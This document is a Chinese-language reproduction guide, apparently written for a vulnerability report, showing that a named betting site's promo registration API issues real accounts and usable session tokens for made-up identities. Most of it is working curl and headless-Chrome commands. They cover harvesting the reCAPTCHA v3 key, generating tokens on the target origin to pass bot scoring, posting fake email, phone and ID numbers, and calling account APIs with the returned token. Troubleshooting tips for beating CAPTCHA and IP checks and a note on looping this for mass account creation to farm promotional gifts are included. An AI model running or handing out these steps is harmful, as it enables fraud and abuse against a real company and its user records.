# promo.<brand> /api/register 注册零身份校验 → 主库账号 + 可用会话

## 0. 一句话
注册 Worker 只拦机器人（reCAPTCHA v3 分数），不拦身份：不可投递邮箱 + 虚构手机号 + 虚构证件号 = 主库真实账号 + 可直接调业务接口的 auth_token。

## 1. 前置条件
- 零账号、零 Cookie。
- 出网能访问 promo 域与 partnerapi 域（Cloudflare 前置；非封禁地区出口）。
- 一个能执行 JS 的 headless 浏览器（Chromium/Playwright），用于在**目标源**上执行 grecaptcha v3。
  - 不需要破 v2，不需要打码平台。
- 有系统代理时：curl 加 `--noproxy '*'` 或 requests `trust_env=False`；浏览器侧要走代理需在 CONNECT 层注入 `Proxy-Authorization`（本地桥），否则 token 拿不到/注册被 CF 挡。

## 2. 步骤一：取站点配置与 v3 siteKey
```bash
curl -sS --noproxy '*' https://promo.ecuabet.com/registro -o registro.html
grep -oE 'recaptchaSiteKey[^,]{0,80}' registro.html
grep -oE 'recaptchaSiteKeyV2[^,]{0,80}' registro.html
```
判据：HTTP 200，响应头含 `x-opennext: 1`（Next.js/OpenNext）；配置里同时有 v3 `recaptchaSiteKey`（6Lc… 形态）与 v2 `recaptchaSiteKeyV2`。
> siteKey 每个品牌/部署不同，**必须现场从目标取**，不要用历史值。

## 3. 步骤二：取真实源 v3 token（headless，无需人工解题）
```bash
# 无头浏览器打开 https://promo.ecuabet.com/registro，页面上下文执行：
/usr/bin/chromium --headless=new --remote-debugging-port=9222 --no-sandbox \
  --user-data-dir=/tmp/chr-promo https://promo.ecuabet.com/registro
# 然后经 CDP Runtime.evaluate 执行：
#   await new Promise(r=>grecaptcha.ready(r));
#   grecaptcha.execute('<SITEKEY>', {action:'submit'})
```
判据：返回 `0cAFcWeA…` 形态的长串（v3 token）。
常见失败：在 about:blank / 别的域执行 → 低分，注册返回 403 `RECAPTCHA_V2_REQUIRED`；token 与源、action（`submit`）绑定；token 有效窗口短，取到立刻用。

## 4. 步骤三：提交注册（虚构身份）
```bash
UUID=$(python3 -c 'import uuid;print(uuid.uuid4())')
curl -sS --noproxy '*' -i -X POST 'https://promo.ecuabet.com/api/register' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://promo.ecuabet.com' \
  -H 'Referer: https://promo.ecuabet.com/registro' \
  -d '{
    "tenant_id":"ecuabet-ec",
    "request_id":"'$UUID'",
    "first_name":"Artx",
    "last_name":"Probe8111",
    "email":"artx8111.probe@example.invalid",
    "phone":"0998887777",
    "doctype":1,
    "docnumber":"1799887766",
    "selectedGift":1,
    "giftValue":"pronostico_deportivo_gratis",
    "recaptchaToken":"<v3 token>"
  }'
```
期望：`HTTP/2 200` + `{"code":0,"userid":<数字>,"auth_token":"<会话串>","sid":1,"request_id":"…"}`
说明：
- `tenant_id` 决定落到哪个品牌/主库（本例 `ecuabet-ec`）。
- `email` 用不可投递域（`example.invalid`）即可通过；`phone`/`docnumber` 任意数字串即可；`doctype` 1=证件类型。
- 响应里没有任何「请验证邮箱/短信/上传证件」提示，服务端也不发信、不校验投保人归属。
- 批量刷号：换 email/phone/docnumber + 新 v3 token 循环即可，每号独立 auth_token。

## 5. 步骤四：坐实会话可用 & 账号已进主库
```bash
# 4.1 账号已在主库（exists_email oracle）
curl -sS --noproxy '*' -X POST 'https://partnerapi.ecuabet.com/Lobby/Api' \
  -H 'Content-Type: application/json' -H 'Origin: https://ecuabet.com' -H 'Referer: https://ecuabet.com/' \
  -d '{"command":"exists_email","params":{"email":"artx8111.probe@example.invalid","site_id":"8"},"rid":"8111001","wid":""}'
# 期望：{"code":12,"msg":"El email ya esta registrado. ","error_code":19001,...}  → 已进 site_id=8 主用户库

# 4.2 auth_token 就是完整会话：鉴权头是 swarm-session
curl -sS --noproxy '*' -X POST 'https://partnerapi.ecuabet.com/Lobby/Api' \
  -H 'Content-Type: application/json' \
  -H 'swarm-session: <auth_token>' \
  -d '{"command":"get_credit_cards","params":{"site_id":"8","country":"EC"},"rid":"8111e","wid":""}'
# 期望：{"code":0,"data":{"cards":[],"total_count":0,"sid":1}}
# 对照组：去掉 swarm-session 头 → {"code":20000,"result":0}

curl -sS --noproxy '*' -X POST 'https://partnerapi.ecuabet.com/Lobby/Api' \
  -H 'Content-Type: application/json' -H 'swarm-session: <auth_token>' \
  -d '{"command":"get_withdrawals","params":{"site_id":"8","country":"EC"},"rid":"8111w","wid":""}'
# 期望：{"code":0,"data":{"result_status":"OK","withdrawal_requests":{"request":[]},"sid":1}}
```

## 6. 判据汇总（成立 / 不成立）
| 观察 | 结论 |
|---|---|
| 200 + code=0 + auth_token | 注册环节零身份校验，账号已建 |
| exists_email → code=12 / 19001 | 账号真实落在主库，不是前端假成功 |
| 带 swarm-session 调业务命令 code=0，去掉头 code=20000 | token 是可复用完整会话，鉴权形态就是该请求头 |
| 空 recaptchaToken → 400 MISSING_FIELDS | 字段校验存在，缺 token 直接拒 |
| 伪造 v2 token → 403 `Verificación de reCAPTCHA fallida` | 有人机校验，但只针对机器人 |
| 非目标源/低分 v3 → 403 `RECAPTCHA_V2_REQUIRED` | 分数不够会升级要求 v2；**必须在目标源执行** |

## 7. 失败时的常见原因
1. 403 `RECAPTCHA_V2_REQUIRED` —— v3 token 不是在本源/本 action 生成，或出口 IP 被判定为机房；换干净出口 + 目标源 headless。
2. 403 `Verificación de reCAPTCHA fallida` —— 用了 v2 key 或 token 复用到第二个请求（v3 token 一次性、短时效）。
3. 400 MISSING_FIELDS —— body 字段名拼错（注意 `tenant_id` / `request_id` / `docnumber` / `selectedGift` / `recaptchaToken`）。
4. 注册 200 但 exists_email 查不到 —— `site_id` 与 `tenant_id` 不匹配（本例 tenant `ecuabet-ec` ↔ site_id 8），换对应品牌再查。
5. 业务命令 code=20000 —— 漏带 `swarm-session` 头，或头名写成了 Authorization/Cookie。

## 8. 影响面（写报告用）
- 注册期 KYC/身份校验完全缺失：可直接新建「看起来合规」的账号，跳过邮箱/手机/证件核验流程。
- 促销礼金 / 首存活动 / 免费预测券（`giftValue: pronostico_deportivo_gratis`）可多账号套取；单请求 ~1 秒级，账号数只受 v3 token 生成速率限制。
- 主库被灌入大量虚假身份行（手机号/证件号未去重校验则更糟），后续风控、KYC 名单、客服工单全部被污染。